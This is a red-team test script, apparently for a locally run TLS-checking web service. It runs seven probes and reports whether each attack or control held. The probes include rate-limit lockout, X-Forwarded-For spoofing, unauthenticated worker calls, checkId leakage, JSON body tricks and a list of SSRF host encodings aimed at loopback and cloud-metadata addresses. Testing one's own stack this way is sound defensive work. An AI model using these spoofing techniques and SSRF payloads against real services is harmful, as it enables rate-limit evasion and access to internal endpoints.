// Red-team live PoC against the locally running stack started by run-live.sh.
// Only loopback traffic: invalid hosts (rejected before any DNS) and the qr_e2e fixture
// hosts (*.e2e-fixture.eu, mapped to loopback TLS servers inside the e2e worker).
// Prints one line per probe: "ATTACK WORKED" (finding reproduced) or "held" (control works).
const A0 = process.env.APP_HOPS0; // TRUSTED_PROXY_HOPS=0 (production default)
const A1 = process.env.APP_HOPS1; // TRUSTED_PROXY_HOPS=1 with no proxy in front
const W = process.env.WORKER_URL;
const results = [];
const log = (id, worked, detail) => {
  results.push({ id, worked });
  console.log(`${worked ? "ATTACK WORKED" : "held         "} ${id}: ${detail}`);
};

async function create(base, host, headers = {}) {
  const res = await fetch(`${base}/api/v1/tls-check`, {
    method: "POST",
    headers: { origin: base, "content-type": "application/json", ...headers },
    body: JSON.stringify({ host }),
  });
  let body = {};
  try { body = await res.json(); } catch {}
  return { status: res.status, body, headers: res.headers };
}

// L1: hops=0 -> a single client exhausts the shared bucket for everyone.
{
  const statuses = [];
  for (let i = 0; i < 10; i++) statuses.push((await create(A0, "localhost")).status);
  const victim = await create(A0, "pq.e2e-fixture.eu", { "x-forwarded-for": "192.0.2.77" });
  log("L1 hops=0 global lockout", victim.status === 429,
    `attacker 10x invalid host -> [${statuses.join(",")}]; unrelated visitor -> ${victim.status} ${JSON.stringify(victim.body)}`);
}

// L2: hops=1 and Next exposed directly -> attacker picks the bucket via X-Forwarded-For.
{
  let ok = 0;
  for (let i = 1; i <= 25; i++) {
    const r = await create(A1, "localhost", { "x-forwarded-for": `198.51.100.${i}` });
    if (r.status !== 429) ok++;
  }
  const noHeader = [];
  for (let i = 0; i < 11; i++) noHeader.push((await create(A1, "localhost")).status);
  log("L2 XFF spoof (hops=1, no proxy)", ok > 10,
    `25 requests with rotating spoofed XFF: ${ok} not rate-limited; without XFF the 11th -> ${noHeader.at(-1)} (Next does not add the socket IP)`);
}

// L3: worker reachable on loopback without the token?
{
  const body = JSON.stringify({ checkId: "3f1c2b8e-4a5d-4e6f-8a9b-0c1d2e3f4a5b", host: "pq.e2e-fixture.eu" });
  const probes = [
    {},
    { authorization: "Bearer " },
    { authorization: "Bearer x".padEnd(70, "x") },
  ];
  const codes = [];
  for (const h of probes) {
    const r = await fetch(`${W}/v1/check`, { method: "POST", headers: { "content-type": "application/json", ...h }, body });
    codes.push(r.status);
  }
  const hz = await fetch(`${W}/healthz`);
  log("L3 worker without token", codes.some((c) => c !== 401), `POST /v1/check -> [${codes.join(",")}]; GET /healthz -> ${hz.status} (unauthenticated, no data)`);
}

// L4: dedupe hands visitor A's checkId to visitor B (hops=1 app, distinct XFF = distinct clients).
{
  const a = await create(A1, "classical.e2e-fixture.eu", { "x-forwarded-for": "192.0.2.201" });
  const b = await create(A1, "CLASSICAL.e2e-fixture.eu.", { "x-forwarded-for": "192.0.2.202" });
  let target = "";
  for (let i = 0; i < 20; i++) {
    const g = await fetch(`${A1}/api/v1/tls-check/${b.body.checkId}`);
    const j = await g.json();
    target = `${j.status} grade=${j.grade} startedAt=${j.startedAt}`;
    if (j.status === "completed" || j.status === "failed") break;
    await new Promise((r) => setTimeout(r, 500));
  }
  log("L4 dedupe checkId disclosure", a.body.checkId && a.body.checkId === b.body.checkId,
    `A=${a.status} ${a.body.checkId}  B=${b.status} ${b.body.checkId}; B reads A's result: ${target}`);
}

// L5: IP-literal encodings / reserved names over HTTP (fresh XFF each so limits do not interfere).
{
  const hosts = ["127.0.0.1", "127.1", "2130706433", "0x7f.1", "0x7f.0x0.0x0.0x1", "[::1]", "[::ffff:127.0.0.1]",
    "169.254.169.254", "metadata.google.internal", "foo.localhost", "ｌｏｃａｌｈｏｓｔ", "127。0。0。1", "a@b.eu",
    "pq.e2e-fixture.eu:8443", "pq.e2e-fixture.eu/x"];
  const bad = [];
  let i = 0;
  for (const h of hosts) {
    const r = await create(A1, h, { "x-forwarded-for": `203.0.113.${++i}` });
    if (r.status !== 400) bad.push(`${h}->${r.status}`);
  }
  log("L5 host encodings accepted", bad.length > 0, bad.length ? bad.join(" ") : `all ${hosts.length} -> 400 invalid_host`);
}

// L6: body tricks (duplicate key, __proto__, wrong type, oversize).
{
  const send = (raw, ct = "application/json", xff = "203.0.113.200") =>
    fetch(`${A1}/api/v1/tls-check`, { method: "POST", headers: { origin: A1, "content-type": ct, "x-forwarded-for": xff }, body: raw }).then((r) => r.status);
  const codes = {
    dupKey: await send('{"host":"pq.e2e-fixture.eu","host":"localhost"}'),
    proto: await send('{"host":"pq.e2e-fixture.eu","__proto__":{"x":1}}', "application/json", "203.0.113.201"),
    array: await send('{"host":["localhost"]}', "application/json", "203.0.113.202"),
    textPlain: await send('{"host":"localhost"}', "text/plain", "203.0.113.203"),
    big: await send(JSON.stringify({ host: "a".repeat(5000) + ".eu" }), "application/json", "203.0.113.204"),
  };
  log("L6 body tricks", codes.dupKey !== 400 || codes.proto !== 400 || codes.array !== 400,
    JSON.stringify(codes));
}

// L7: result page headers (X1/I2 controls).
{
  const r = await fetch(`${A1}/check/3f1c2b8e-4a5d-4e6f-8a9b-0c1d2e3f4a5b`);
  const csp = r.headers.get("content-security-policy") ?? "";
  const ok = r.headers.get("x-robots-tag") === "noindex" && (r.headers.get("cache-control") ?? "").includes("no-store") &&
    csp.includes("'nonce-") && !csp.includes("unsafe-inline' 'strict") && csp.includes("frame-ancestors 'none'");
  log("L7 result page headers", !ok,
    `x-robots-tag=${r.headers.get("x-robots-tag")} cache-control=${r.headers.get("cache-control")} csp=${csp.slice(0, 80)}...`);
}

console.log(`\n${results.filter((r) => r.worked).length}/${results.length} attacks worked`);
